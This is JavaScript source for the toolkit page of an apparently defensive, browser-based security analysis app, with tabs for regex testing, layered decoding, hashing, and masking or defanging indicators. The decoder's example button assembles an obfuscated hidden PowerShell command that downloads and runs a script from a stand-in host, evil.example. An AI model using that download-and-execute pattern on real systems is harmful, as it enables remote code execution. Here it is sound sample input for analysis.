(function (root) {
  const CF = root.CF, UI = CF.ui, { h, set } = UI;
  const st = { re: CF.REGEX_LIB[8].p, ci: false, sample: CF.REGEX_SAMPLE, dec: '', way: 'peel', hash: '', cmp: '', file: null, mask: '', words: '', job: 'mask' };
  UI.toDecoder = (t) => { st.dec = t; st.way = 'peel'; location.hash = '#toolkit/decode'; };

  function regex(box) {
    const err = h('div'), out = h('div', { class: 'stack' }), exp = h('div', { class: 'stack' }), tools = h('div', { class: 'stack' });
    let turn = 0;
    async function run() {
      const me = ++turn; set(err);
      if (!st.re) { set(out, h('p', { class: 'dim' }, 'Type a pattern, or pick a ready-made one.')); set(exp); set(tools); return; }
      let m; try { m = await CF.matchSafe(st.re, 'm' + (st.ci ? 'i' : ''), st.sample); } catch (e) { if (me === turn) { set(err, UI.msg('bad', 'This pattern does not work.', e.message)); set(out); set(exp); set(tools); } return; }
      if (me !== turn) return;
      const parts = []; let at = 0; m.forEach(x => { if (!x.text) return; parts.push(st.sample.slice(at, x.at), h('mark', {}, x.text)); at = x.at + x.text.length; }); parts.push(st.sample.slice(at));
      const names = m[0] && m[0].named ? Object.keys(m[0].named) : [], cols = m[0] ? (names.length ? names : m[0].groups.map((_, i) => 'Group ' + (i + 1))) : [];
      set(out, h('h2', {}, m.length === 1 ? '1 match' : `${m.length} matches`), h('pre', {}, parts), cols.length > 0 && h('div', { class: 'scroll' }, h('table', {}, h('thead', {}, h('tr', {}, cols.map(c => h('th', {}, c)))), h('tbody', {}, m.slice(0, 50).map(x => h('tr', {}, cols.map((c, i) => h('td', { class: 'mono' }, (names.length ? x.named[c] : x.groups[i]) ?? ''))))))));
      set(exp, h('h2', {}, 'What each part means'), UI.lines(CF.explainRegex(st.re).map(p => ({ code: '  '.repeat(p.depth) + p.code, text: [p.text.charAt(0).toUpperCase() + p.text.slice(1)] }))));
      set(tools, h('h2', {}, 'Use it in your tools'), CF.regexTools(st.re, st.ci).map(t => h('div', { class: 'stack' }, h('h3', {}, t.tool), UI.code(t.code), h('p', { class: 'small ' + (t.bad ? '' : 'dim') }, t.bad && h('span', { class: 'pill warn' }, 'Check'), t.bad && ' ', t.tip))));
    }
    const later = UI.debounce(run, 200), inp = h('input', { type: 'text', class: 'mono', value: st.re, spellcheck: 'false', autocapitalize: 'off', oninput: e => { st.re = e.target.value; later(); } });
    set(box, h('section', { class: 'panel' }, h('div', { class: 'row' }, UI.field('Ready-made patterns', UI.select([['', 'Choose one'], ...CF.REGEX_LIB.map((r, i) => [String(i), r.n])], '', v => { if (v === '') return; st.re = inp.value = CF.REGEX_LIB[v].p; UI.toast(CF.REGEX_LIB[v].d); run(); })), h('label', { class: 'check' }, h('input', { type: 'checkbox', checked: st.ci, onchange: e => { st.ci = e.target.checked; run(); } }), 'Ignore case')), UI.field('Pattern', inp), err, UI.field('Sample logs', UI.editor(st.sample, v => { st.sample = v.slice(0, 200000); later(); }, { rows: 8 }))), h('section', { class: 'panel' }, out), h('div', { class: 'two' }, h('section', { class: 'panel' }, exp), h('section', { class: 'panel' }, tools)));
    run();
  }

  function decode(box) {
    const out = h('section', { class: 'panel' }); let turn = 0;
    const ways = [['peel', 'Peel every layer automatically'], ...Object.entries(CF.DECODERS).flatMap(([k, d]) => [['d:' + k, 'Decode ' + d.name]]), ...Object.entries(CF.DECODERS).filter(([k]) => k !== 'reverse' && k !== 'rot13').map(([k, d]) => ['e:' + k, 'Encode as ' + d.name])];
    async function run() {
      const me = ++turn, s = st.dec; let r;
      if (!s.trim()) return set(out, h('p', { class: 'dim' }, 'The result appears here.'));
      if (st.way === 'peel') {
        const p = await CF.peel(s); if (me !== turn) return;
        r = p.steps.length ? [h('h2', {}, p.steps.length === 1 ? '1 layer found' : `${p.steps.length} layers found`), p.steps.map((x, i) => h('div', { class: 'stack' }, h('h3', {}, `${i + 1}. ${x.name}`), x.part && h('p', { class: 'small dim' }, 'Only the encoded part was decoded.'), x.out === null ? [UI.msg('warn', x.what), UI.code(x.hex)] : UI.code(x.out))), iocs(p.final)]
          : [UI.msg('info', 'No known layer was found.', 'It may be plain text, a hash or encrypted. You can still choose one decoder above.'), CF.idHash(s).length > 0 && h('p', {}, `It looks like ${CF.idHash(s)[0].name}. Hashes cannot be decoded, only looked up.`), iocs(s)];
      } else {
        const [m, k] = st.way.split(':'), d = CF.DECODERS[k];
        try { const x = m === 'd' ? await d.dec(s) : { text: d.enc(s) }; if (me !== turn) return; r = [h('h2', {}, 'Result'), x.text === null ? [UI.msg('warn', x.what), UI.code(x.hex)] : UI.code(x.text), x.extra && h('p', { class: 'small dim' }, 'It was also compressed with ' + x.extra + '.')]; } catch (e) { if (me !== turn) return; r = UI.msg('bad', 'This could not be decoded.', /atob|URI|Invalid/.test(e.message) ? 'The text does not fit this format.' : e.message); }
        r = [r, h('p', { class: 'small dim' }, d.note)];
      }
      set(out, r);
    }
    const iocs = (t) => { const l = CF.iocs(t); return l.length > 0 && h('div', { class: 'stack' }, h('h2', {}, 'Found inside'), iocTable(l)); };
    set(box, h('section', { class: 'panel' }, UI.field('What to do', UI.select(ways, st.way, v => { st.way = v; run(); })), UI.field('Text', UI.editor(st.dec, v => { st.dec = v; later(); }, { rows: 7, class: '', placeholder: 'Paste Base64, hex, a web address or a whole PowerShell command' })), h('div', { class: 'row' }, h('button', { onclick: () => { st.dec = 'powershell.exe -NoP -W Hidden -enc ' + CF.DECODERS.pwsh.enc("$s=[Convert]::FromBase64String('" + CF.DECODERS.base64.enc("IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')") + "')"); st.way = 'peel'; decode(box); } }, 'Try an example')), h('p', { class: 'small dim' }, 'Decoding only shows text. Nothing is run.')), out);
    const later = UI.debounce(run, 200); run();
  }
  const iocTable = (l) => h('div', { class: 'scroll' }, h('table', {}, h('tbody', {}, l.map(([k, v]) => h('tr', {}, h('th', { class: 'tight' }, k), h('td', { class: 'mono' }, v.map(x => h('div', {}, x)))))))); 

  function hash(box) {
    const out = h('div', { class: 'stack' }), idb = h('div', { class: 'stack' }), cm = h('div'); let turn = 0, sums = {};
    async function run() {
      const me = ++turn; let b, label;
      if (st.file) { if (st.file.size > 500 * 1048576) return set(out, UI.msg('bad', 'This file is larger than 500 MB.', 'Use Get-FileHash or sha256sum instead.')); set(out, h('p', { class: 'dim' }, 'Calculating...')); b = new Uint8Array(await st.file.arrayBuffer()); label = st.file.name; } else { b = new TextEncoder().encode(st.hash); label = 'the text'; }
      const r = await CF.hashAll(b); if (me !== turn) return; sums = r;
      set(out, h('p', { class: 'small dim' }, `Hashes of ${label} (${b.length.toLocaleString()} bytes)`), Object.entries(r).map(([k, v]) => h('div', { class: 'stack' }, h('div', { class: 'row' }, h('h3', {}, k), h('span', { class: 'pill ' + CF.HASH_INFO[k].tone }, CF.HASH_INFO[k].safe)), UI.code(v), h('p', { class: 'small dim' }, CF.HASH_INFO[k].use)))); check();
    }
    function check() {
      const c = st.cmp.trim(); if (!c) { set(cm); return set(idb); }
      const hit = Object.entries(sums).find(([, v]) => v.toLowerCase() === c.toLowerCase()), id = CF.idHash(c), plain = /^[a-f0-9]{32,64}$/i.test(c) && [32, 40, 64].includes(c.length);
      set(cm, hit ? UI.msg('ok', `Match. It equals the ${hit[0]} on this page.`) : UI.msg('info', 'It does not match any hash on this page.', 'Even one changed byte gives a completely different hash.'));
      set(idb, h('h3', {}, 'What kind of hash is it?'), id.length ? h('ul', { class: 'tree' }, id.map(x => h('li', {}, x.name, h('span', { class: 'dim' }, x.why)))) : h('p', {}, 'It does not look like a common hash.'), plain && h('p', {}, h('a', { href: 'https://www.virustotal.com/gui/search/' + c, target: '_blank', rel: 'noopener noreferrer' }, 'Look it up on VirusTotal'), h('span', { class: 'small dim' }, ' This opens their site and sends only the hash.')));
    }
    const later = UI.debounce(run, 150), fname = h('span', { class: 'small dim' }, st.file ? st.file.name : ''), ta = UI.editor(st.hash, v => { st.hash = v; st.file = null; fname.textContent = ''; later(); }, { rows: 4, class: '' });
    set(box, h('div', { class: 'two' }, h('div', { class: 'stack' }, h('section', { class: 'panel' }, UI.field('Text to hash', ta), h('div', { class: 'row' }, UI.field('Or choose a file', h('input', { type: 'file', onchange: e => { st.file = e.target.files[0] || null; run(); } })), fname), h('p', { class: 'small dim' }, 'The file stays on this computer.')), h('section', { class: 'panel' }, h('h2', {}, 'Identify or compare a hash'), UI.field('Paste a hash', h('input', { type: 'text', class: 'mono', value: st.cmp, spellcheck: 'false', oninput: e => { st.cmp = e.target.value; check(); } })), cm, idb), h('section', { class: 'panel' }, h('h2', {}, 'Can a hash be decoded?'), h('p', {}, 'No. A hash is one-way: it is a fingerprint, not a hidden message. Base64 is only a different way of writing the same data, so anyone can reverse it.'), h('p', {}, '"Cracking" a hash means guessing many inputs until one gives the same result. That is why short passwords fall quickly.'))), h('section', { class: 'panel' }, out))); run();
  }

  function mask(box) {
    const out = h('section', { class: 'panel' });
    const run = () => {
      const t = st.mask; if (!t.trim()) return set(out, h('p', { class: 'dim' }, 'The result appears here.'));
      if (st.job === 'mask') { const r = CF.mask(t, st.words.split(',').map(x => x.trim())); return set(out, h('h2', {}, 'Safe to share?'), h('p', { class: 'small' }, 'Read it once yourself. Names without a label, such as user=, are only hidden if you list them above.'), UI.code(r.text), r.map.length > 0 && [h('h3', {}, 'What was replaced (keep this private)'), h('div', { class: 'scroll' }, h('table', {}, h('tbody', {}, r.map.map(m => h('tr', {}, h('td', { class: 'mono' }, m.from), h('td', { class: 'mono' }, m.to))))))]); }
      if (st.job === 'ioc') { const l = CF.iocs(t); return set(out, l.length ? [h('h2', {}, 'Indicators found'), iocTable(l), h('div', { class: 'row' }, h('button', { onclick: () => UI.copy(l.flatMap(x => x[1]).join('\n')) }, 'Copy as a list'), h('button', { onclick: () => UI.copy(CF.defang(l.flatMap(x => x[1]).join('\n'))) }, 'Copy defanged'))] : h('p', {}, 'No indicators were found.')); }
      set(out, h('h2', {}, 'Result'), UI.code(st.job === 'defang' ? CF.defang(t) : CF.refang(t)), h('p', { class: 'small dim' }, 'Defanged addresses cannot be clicked by accident, so analysts use them in reports and chats.'));
    };
    const words = UI.field('Company names, users or hosts to hide (separate with commas)', h('input', { type: 'text', value: st.words, oninput: e => { st.words = e.target.value; run(); } })); words.hidden = st.job !== 'mask';
    set(box, h('section', { class: 'panel' }, UI.field('What to do', UI.select([['mask', 'Hide sensitive details before sharing'], ['ioc', 'Collect IPs, domains, URLs and hashes'], ['defang', 'Defang (make links safe)'], ['refang', 'Undo defanging']], st.job, v => { st.job = v; words.hidden = v !== 'mask'; run(); })), words, UI.field('Text', UI.editor(st.mask, v => { st.mask = v; run(); }, { rows: 9, class: '' })), h('div', { class: 'row' }, h('button', { onclick: () => { st.mask = CF.REGEX_SAMPLE; mask(box); } }, 'Try sample logs'))), out); run();
  }

  UI.pages.toolkit = (main, sub) => {
    const T = { regex: ['Regex', regex], decode: ['Decoders', decode], hash: ['Hashes', hash], mask: ['Mask and collect', mask] }; if (!T[sub]) sub = 'regex';
    const box = h('div', { class: 'stack', style: 'gap:18px' });
    set(main, UI.head('Toolkit', 'Small everyday tools. Everything stays on this computer.'), UI.tabs(Object.entries(T).map(([k, v]) => [k, v[0]]), sub, k => { location.hash = '#toolkit/' + k; }, 'Tools'), box); T[sub][1](box);
  };
})(globalThis);
